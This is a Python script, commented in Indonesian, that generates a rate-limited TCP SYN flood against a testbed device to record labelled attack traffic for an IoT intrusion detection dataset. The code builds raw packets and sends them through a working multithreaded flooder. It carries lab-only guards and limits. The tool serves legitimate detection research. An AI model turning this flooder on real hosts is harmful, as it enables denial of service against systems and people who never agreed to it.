#!/usr/bin/env python3
"""
SYN Flood (uji lab) v1.0 — perekam dataset TCP SYN untuk IDS GARDA-IoT
======================================================================
Mengirim paket TCP SYN ber-laju terbatas ke satu port korban di testbed
(bawaan: ESP32 port 80) untuk merekam contoh serangan SYN flood berlabel.
Gaya dan integrasinya sama dengan dos_attack.py:

  * registrasi klien uji ke IDS (/register-test-client) sebagai bukti atribusi,
  * label otomatis /setlabel "dos" saat mulai dan "normal" saat selesai
    (scenario berisi "syn-flood-..."), sehingga sampel terekam berlabel benar,
  * ringkasan per run disimpan ke runs/<run_id>.json,
  * parameter laju/durasi/port dari command line.

Penjaga sasaran (garda_attack_common.assert_lab_target) menolak berjalan bila
sasaran bukan alamat testbed (publik/global atau di luar daftar lab). Penjaga
ini tidak bisa dimatikan lewat argumen.

=======================  HANYA UNTUK LAB TERTUTUP  =======================
Jalankan HANYA dari network namespace ids-attacker di Raspberry Pi sendiri:

  sudo ip netns exec ids-attacker venv/bin/python syn_flood.py --yes
  sudo ip netns exec ids-attacker venv/bin/python syn_flood.py --rate 500 --duration 60
  sudo ip netns exec ids-attacker venv/bin/python syn_flood.py --dry-run   # cek saja

Perlu root (raw socket). Jangan jalankan langsung dari host, jangan menembak
perangkat/jaringan pihak lain. Untuk dataset bersih, jalankan dengan IPS mati
di server (GARDA_IPS_ENABLED=false) supaya trafik tidak dibuang firewall.

Catatan teknis: paket memakai IP sumber lokal namespace (mis. 10.200.0.2);
di jalur keluar NAT/masquerade menulis ulang sumbernya. Skrip ini TIDAK
memalsukan IP sumber acak — atribusi penyerang justru salah satu tujuan riset,
jadi sumber dibiarkan tetap dan hanya port sumber yang diacak (perilaku satu
host nyata yang membanjiri SYN).
=========================================================================
"""

import argparse
import os
import random
import signal
import socket
import struct
import sys
import threading
import time
from datetime import datetime

import garda_attack_common as common

# Batas aman (lab): laju dan jumlah thread sengaja dibatasi.
MAX_RATE_PPS = 20000
MAX_WORKERS = 32
MAX_DURATION = 3600


# =========================================================
# 1. PEMBUATAN PAKET (murni; diuji tanpa jaringan)
# =========================================================

def checksum(data: bytes) -> int:
    """Checksum Internet 16-bit (RFC 1071) atas `data`."""
    if len(data) % 2:
        data += b"\x00"
    total = 0
    for i in range(0, len(data), 2):
        total += (data[i] << 8) + data[i + 1]
    total = (total >> 16) + (total & 0xFFFF)
    total += total >> 16
    return (~total) & 0xFFFF


def build_ip_header(src_ip: str, dst_ip: str, payload_len: int, ident: int, ttl: int = 64) -> bytes:
    """Header IPv4 20 byte (tanpa opsi) untuk paket TCP."""
    total_len = 20 + payload_len
    header = struct.pack(
        "!BBHHHBBH4s4s",
        (4 << 4) | 5,          # Version (4) + IHL (5 words)
        0,                     # DSCP/ECN
        total_len,
        ident & 0xFFFF,
        0,                     # flags + fragment offset
        ttl,
        socket.IPPROTO_TCP,
        0,                     # checksum (diisi di bawah)
        socket.inet_aton(src_ip),
        socket.inet_aton(dst_ip),
    )
    chk = checksum(header)
    return header[:10] + struct.pack("!H", chk) + header[12:]


def build_tcp_syn(src_ip: str, dst_ip: str, src_port: int, dst_port: int,
                  seq: int, window: int = 64240) -> bytes:
    """Segmen TCP 20 byte dengan flag SYN dan checksum benar."""
    offset_flags_syn = 0x02            # hanya SYN
    data_offset = (5 << 4)             # 5 words, tanpa opsi
    tcp = struct.pack(
        "!HHIIBBHHH",
        src_port, dst_port,
        seq & 0xFFFFFFFF,
        0,                             # ack number
        data_offset, offset_flags_syn,
        window,
        0,                             # checksum (diisi di bawah)
        0,                             # urgent pointer
    )
    pseudo = struct.pack(
        "!4s4sBBH",
        socket.inet_aton(src_ip), socket.inet_aton(dst_ip),
        0, socket.IPPROTO_TCP, len(tcp),
    )
    chk = checksum(pseudo + tcp)
    return tcp[:16] + struct.pack("!H", chk) + tcp[18:]


def build_syn_packet(src_ip: str, dst_ip: str, src_port: int, dst_port: int,
                     seq: int, ident: int) -> bytes:
    """Paket IP+TCP SYN utuh (untuk raw socket IP_HDRINCL)."""
    tcp = build_tcp_syn(src_ip, dst_ip, src_port, dst_port, seq)
    return build_ip_header(src_ip, dst_ip, len(tcp), ident) + tcp


def tcp_checksum_valid(src_ip: str, dst_ip: str, tcp_segment: bytes) -> bool:
    """True bila checksum TCP pada segmen sudah benar (untuk pengujian)."""
    pseudo = struct.pack(
        "!4s4sBBH",
        socket.inet_aton(src_ip), socket.inet_aton(dst_ip),
        0, socket.IPPROTO_TCP, len(tcp_segment),
    )
    return checksum(pseudo + tcp_segment) == 0


# =========================================================
# 2. PENGATUR LAJU (murni; diuji dengan jam tiruan)
# =========================================================

class Pacer:
    """Pembatas laju per thread (token sederhana). `clock`/`sleep` bisa
    diganti untuk pengujian."""

    def __init__(self, rate_pps, clock=time.monotonic, sleep=time.sleep):
        self.interval = 1.0 / rate_pps if rate_pps > 0 else 0.0
        self.clock = clock
        self.sleep = sleep
        self._next = None

    def wait(self):
        if self.interval <= 0:
            return
        now = self.clock()
        if self._next is None:
            self._next = now
        delay = self._next - now
        if delay > 0:
            self.sleep(delay)
        self._next += self.interval


# =========================================================
# 3. PENGIRIM (bagian ber-hak akses; diisolasi agar bisa ditiru)
# =========================================================

class RawSender:
    def __init__(self):
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
        self.sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)

    def send(self, packet: bytes, dst_ip: str, dst_port: int):
        self.sock.sendto(packet, (dst_ip, dst_port))

    def close(self):
        try:
            self.sock.close()
        except OSError:
            pass


def local_source_ip(dst_ip, fallback=None):
    """IP sumber yang dipakai kernel menuju dst_ip (tanpa mengirim apa pun)."""
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect((dst_ip, 9))
        return s.getsockname()[0]
    except OSError:
        return fallback or common.expected_attacker_ip()
    finally:
        s.close()


# =========================================================
# 4. STATE + WORKER
# =========================================================

class Stats:
    def __init__(self):
        self.sent = 0
        self.failed = 0
        self.lock = threading.Lock()


def log(msg):
    print(f"[{datetime.now().strftime('%H:%M:%S')}] {msg}", flush=True)


def worker(sender, src_ip, dst_ip, dst_port, rate_pps, stop_event, pause_event, stats):
    pacer = Pacer(rate_pps)
    rnd = random.Random()
    while not stop_event.is_set():
        if pause_event.is_set():
            stop_event.wait(0.1)
            continue
        pacer.wait()
        if stop_event.is_set():
            break
        packet = build_syn_packet(
            src_ip, dst_ip, rnd.randint(1024, 65535), dst_port,
            rnd.randint(0, 0xFFFFFFFF), rnd.randint(0, 0xFFFF))
        try:
            sender.send(packet, dst_ip, dst_port)
            with stats.lock:
                stats.sent += 1
        except OSError:
            with stats.lock:
                stats.failed += 1
            stop_event.wait(0.01)


def monitor(stats, t_start, stop_event, pause_event):
    while not stop_event.wait(5):
        with stats.lock:
            sent, failed = stats.sent, stats.failed
        elapsed = max(time.monotonic() - t_start, 0.001)
        state = "JEDA" if pause_event.is_set() else "SERANG"
        log(f"[MONITOR] {state} | SYN terkirim: {sent} | gagal: {failed} | "
            f"laju efektif: {sent / elapsed:.0f} pps")


# =========================================================
# 5. MAIN
# =========================================================

def parse_args(argv=None):
    p = argparse.ArgumentParser(description="GARDA-IoT SYN flood test (lab only)")
    p.add_argument("--target", default="", help="host/IP korban (bawaan: GARDA_ESP32_IP)")
    p.add_argument("--port", type=int, default=80, help="port TCP korban (bawaan 80)")
    p.add_argument("--rate", type=float, default=300,
                   help=f"laju total paket/detik (bawaan 300, maks {MAX_RATE_PPS})")
    p.add_argument("--duration", type=float, default=80, help="durasi total (detik), bawaan 80")
    p.add_argument("--workers", type=int, default=4,
                   help=f"jumlah thread pengirim (bawaan 4, maks {MAX_WORKERS})")
    p.add_argument("--pulse", default="", help="mode putus-sambung ON:OFF detik, mis. 15:10")
    p.add_argument("--scenario", default="", help="nama skenario untuk dataset")
    p.add_argument("--no-label", action="store_true", help="jangan panggil /setlabel")
    p.add_argument("--yes", "-y", action="store_true", help="tanpa menekan ENTER")
    p.add_argument("--dry-run", action="store_true",
                   help="cek penjaga + bangun contoh paket, tidak mengirim apa pun")
    return p.parse_args(argv)


def validate(args):
    if not (1 <= args.port <= 65535):
        sys.exit("[CONFIG ERROR] --port harus 1..65535")
    if not (0 < args.rate <= MAX_RATE_PPS):
        sys.exit(f"[CONFIG ERROR] --rate harus 1..{MAX_RATE_PPS}")
    if not (0 < args.duration <= MAX_DURATION):
        sys.exit(f"[CONFIG ERROR] --duration harus 1..{MAX_DURATION} detik")
    if not (1 <= args.workers <= MAX_WORKERS):
        sys.exit(f"[CONFIG ERROR] --workers harus 1..{MAX_WORKERS}")
    pulse_on = pulse_off = 0.0
    if args.pulse:
        try:
            pulse_on, pulse_off = (float(x) for x in args.pulse.split(":"))
            assert pulse_on > 0 and pulse_off > 0
        except Exception:
            sys.exit("[CONFIG ERROR] --pulse harus berbentuk ON:OFF, mis. 15:10")
    return pulse_on, pulse_off


def main(argv=None):
    args = parse_args(argv)
    pulse_on, pulse_off = validate(args)

    target = args.target or common.default_target()
    # PENJAGA LAB: menolak sasaran publik atau di luar daftar lab.
    try:
        resolved = common.assert_lab_target(target)
    except common.LabTargetError as exc:
        sys.exit(f"[PENJAGA LAB] {exc}")
    dst_ip = resolved[0]

    scenario = args.scenario or (
        f"syn-flood-pulse-{args.pulse}-{int(args.rate)}pps-p{args.port}" if args.pulse
        else f"syn-flood-{int(args.rate)}pps-{args.workers}w-p{args.port}")
    run_id = common.make_run_id()
    src_ip = local_source_ip(dst_ip)

    print("=" * 65)
    print(" SYN Flood (uji lab) v1.0 — perekam dataset TCP SYN")
    print("=" * 65)
    print(f" Run ID       : {run_id}")
    print(f" Skenario     : {scenario}")
    print(f" Sasaran      : {target} -> {dst_ip}:{args.port}")
    print(f" IP sumber    : {src_ip} (akan di-NAT di jalur keluar)")
    print(f" IDS Server   : {common.ids_server_url()}")
    print(f" Laju target  : {args.rate:g} pps ({args.workers} thread)")
    print(f" Durasi       : {args.duration:g} detik")
    print(f" Pulse        : {args.pulse or 'tidak'}")
    print(f" Label otomatis: {'tidak' if args.no_label else 'ya (dos -> normal)'}")
    print("=" * 65)

    if args.dry_run:
        sample = build_syn_packet(src_ip, dst_ip, 40000, args.port, 0x12345678, 0xABCD)
        ok = tcp_checksum_valid(src_ip, dst_ip, sample[20:])
        print("[DRY-RUN] Penjaga lab lolos. Tidak ada paket yang dikirim.")
        print(f"[DRY-RUN] Contoh paket SYN {len(sample)} byte, checksum TCP "
              f"{'valid' if ok else 'TIDAK VALID'}:")
        print("          " + sample.hex())
        return 0

    try:
        token = common.read_token()
    except Exception as exc:
        sys.exit(f"[CONFIG ERROR] Token tidak terbaca: {exc}")

    if not args.yes:
        input("\nTekan ENTER untuk registrasi dan memulai pengujian...")

    try:
        sender = RawSender()
    except PermissionError:
        sys.exit("[STOP] Butuh root untuk raw socket. Jalankan: "
                 "sudo ip netns exec ids-attacker venv/bin/python syn_flood.py")
    except OSError as exc:
        sys.exit(f"[STOP] Tidak bisa membuka raw socket: {exc}")

    client = common.IdsClient(token=token, log=log)
    if not client.register():
        sender.close()
        sys.exit("[STOP] Registrasi gagal. Tidak ada trafik pengujian.")

    labelled = False
    if not args.no_label:
        labelled = client.set_label("dos", run_id, scenario)
        if not labelled:
            log("[WARN] Label 'dos' gagal; data tetap direkam tetapi labelnya salah.")

    stop_event = threading.Event()
    pause_event = threading.Event()
    stats = Stats()

    def handle_exit(sig, frame):
        if not stop_event.is_set():
            print()
            log("[STOP] Sinyal berhenti diterima. Menghentikan pengujian...")
            stop_event.set()

    signal.signal(signal.SIGINT, handle_exit)
    signal.signal(signal.SIGTERM, handle_exit)

    log("[START] Memulai SYN flood...")
    started_at = common.now_iso()
    t_start = time.monotonic()
    deadline = t_start + args.duration
    rate_each = args.rate / args.workers

    threading.Thread(target=monitor, args=(stats, t_start, stop_event, pause_event),
                     daemon=True).start()
    workers = [threading.Thread(
        target=worker,
        args=(sender, src_ip, dst_ip, args.port, rate_each, stop_event, pause_event, stats),
        daemon=True) for _ in range(args.workers)]
    for w in workers:
        w.start()

    last_register = time.monotonic()
    phase_start = time.monotonic()
    phases = []
    try:
        while not stop_event.is_set():
            now = time.monotonic()
            if now >= deadline:
                log(f"[STOP] Durasi {args.duration:g} detik tercapai.")
                break
            if pulse_on:
                limit = pulse_off if pause_event.is_set() else pulse_on
                if now - phase_start >= limit:
                    phases.append({"state": "off" if pause_event.is_set() else "on",
                                   "seconds": round(now - phase_start, 2)})
                    (pause_event.clear if pause_event.is_set() else pause_event.set)()
                    log("[PULSE] " + ("dilanjutkan" if not pause_event.is_set() else "dijeda"))
                    phase_start = now
            if now - last_register >= 120:
                client.register(quiet=True)
                last_register = now
            stop_event.wait(0.2)
    finally:
        stop_event.set()
        for w in workers:
            w.join(timeout=3)
        sender.close()
        if labelled:
            client.set_label("normal", run_id, scenario)

    duration = time.monotonic() - t_start
    with stats.lock:
        sent, failed = stats.sent, stats.failed

    summary = {
        "run_id": run_id, "attack": "syn-flood", "scenario": scenario,
        "started_at": started_at, "ended_at": common.now_iso(),
        "duration_seconds": round(duration, 2), "target": f"{dst_ip}:{args.port}",
        "source_ip": src_ip, "attacker_ip": common.expected_attacker_ip(),
        "rate_target_pps": args.rate, "workers": args.workers, "pulse": args.pulse or None,
        "syn_sent": sent, "syn_failed": failed,
        "rate_effective_pps": round(sent / max(duration, 0.001), 2),
        "labelled": labelled, "pulse_phases": phases,
    }
    try:
        path = common.save_summary(summary, run_id=run_id)
        log(f"[OK] Ringkasan: {path}")
    except OSError as exc:
        log(f"[WARN] Ringkasan tidak tersimpan: {exc}")

    print("\n" + "=" * 65)
    print(" PENGUJIAN SELESAI")
    print("=" * 65)
    print(f" Run ID          : {run_id}")
    print(f" Durasi          : {duration:.2f} detik")
    print(f" SYN terkirim    : {sent}")
    print(f" SYN gagal       : {failed}")
    print(f" Laju efektif    : {summary['rate_effective_pps']:.1f} pps")
    print("=" * 65)
    return 0


if __name__ == "__main__":
    sys.exit(main())
